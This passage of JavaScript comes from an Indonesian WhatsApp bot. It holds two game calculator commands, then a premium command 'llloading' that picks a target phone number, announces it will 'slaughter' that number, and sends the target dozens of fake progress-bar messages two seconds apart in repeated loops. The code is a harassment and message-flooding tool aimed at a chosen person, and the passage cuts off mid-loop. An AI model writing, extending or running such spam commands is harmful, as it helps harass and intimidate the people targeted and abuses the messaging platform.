if (!cwl || cwl.length !== 3) return reply('Contoh penggunaan:\n.cwr <total_pertandingan> <win_rate_sekarang> <target_win_rate>');

const tMatch = parseFloat(cwl[0]);
const tWr = parseFloat(cwl[1]);
const wrReq = parseFloat(cwl[2]);

if (isNaN(tMatch) || isNaN(tWr) || isNaN(wrReq)) {
  return reply('Input tidak valid. Pastikan semua input berupa angka.');
}

const resultNum = calc.cwr(tMatch, tWr, wrReq);
const tekl = `BOT CALC WINRATE

Anda memerlukan sekitar ${resultNum} win tanpa lose untuk mendapatkan win rate ${wrReq}%`;
reply(tekl);
}
break;
case 'cz': {

if (!text) return reply('Contoh penggunaan:\n.cz <zodiac_point>');
if (isNaN(text)) {
  return reply('Input tidak valid. Pastikan input berupa angka.');
}

const zodiacPoint = Number(text);
const diamondsNeeded = calc.cz(zodiacPoint);
reply(`BOT CALC ZODIAK

Total maksimal diamond yang dibutuhkan: ${diamondsNeeded}`);
}
break;

case 'llloading' : {
 if (!isPremium) return m.reply(`*khusus Premium*`)
Pe = m.mentionedJid[0] ? m.mentionedJid[0] : m.quoted ? m.quoted.sender : text.replace(/[^0-9]/g,'')+"@s.whatsapp.net"
dica.sendMessage(from, {text: '*OTW BANTAI NOMOR TERSEBUT* ま'}, {quoted: m})
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 8O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 9O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 100%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*SELESAI* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 1O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 2O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 3O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 4O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 5O%*'}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 6O%* '}, {quoted:digezzz})
await sleep(2000)
dica.sendMessage(Pe, {text: '*[̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅_̲̅] 7O%* '}, {quoted:digezzz})
await sleep(2000)
